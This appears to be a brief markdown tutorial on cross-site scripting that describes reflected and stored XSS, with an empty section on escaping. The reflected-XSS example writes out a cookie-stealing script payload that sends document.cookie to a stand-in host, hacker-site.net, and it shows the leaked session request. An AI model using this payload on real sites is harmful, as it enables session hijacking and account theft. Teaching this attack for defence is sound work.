# XSS security 
### [Go footer](#footer)
- **[1.What is XSS](#1-what-is-xss)**
- **[2.Escape](#2-escape)** 
***

## 1. What is XSS 
### [Go header](#xss-security)
![Reflected Cross-site Scripting](https://4.bp.blogspot.com/-BcgK8AQ5F9g/W8GXQofZFwI/AAAAAAAABBw/vpm6UWEJ1EgJjylKIfxxQS_c7ua1h0GzQCLcBGAs/s1600/XSS-Chuong01-Hinh01.png)
```php
- with name is : Cross-site scripting
```
### 1.1 Reflected XSS (Specification CLIENT whom HACKER want to hack)
```diff 
Example 
1. CLIENT has a session when access a website.
+ Set-Cookie: sessId=5e2c648fa5ef8d653adeede595dcde6f638639e4e59d4

2. HACKER send to CLIENT
- URL :http://example.com/name=<script>var+i=new+Image;+i.src=”http://hacker-site.net/”%2bdocument.cookie;</script>

3. CLIENT access to above url.

4. Server responses to CLIENT archive datas have in request (Javascript of HACKER)

5. Browser of CLIENT execute the Javascript of HACKER

SCRIPT OF HACKER 

- var i=new Image; i.src=”http://hacker-site.net/”+document.cookie;

this script execute request to HACKER site with parameter is CLIENT'S cookie
- GET /sessId=5e2c648fa5ef8d653adeede595dcde6f638639e4e59d4 HTTP/1.1
- Host: hacker-site.net

6. HACKER knew sessionID of CLIENT. So Hacker gain permission of CLIENT on this session.
```

### 1.2 Stored XSS (Many CLIENTS)
```diff
To execute this attack. Hacker must through 2 steps 

+ 1. Insert script into database by from input (textarea, input, form...)
+ 2. Waiting for CLIENT access to website and do something with hacker's data was stored in database
```
![Stored Cross-site scripting](http://genknews.genkcdn.vn/thumb_w/640/2017/stored-xss-1485191307895.gif)
## 2. Escape
### [Go header](#xss-security)




# Footer 

## [Go Header](#xss-security)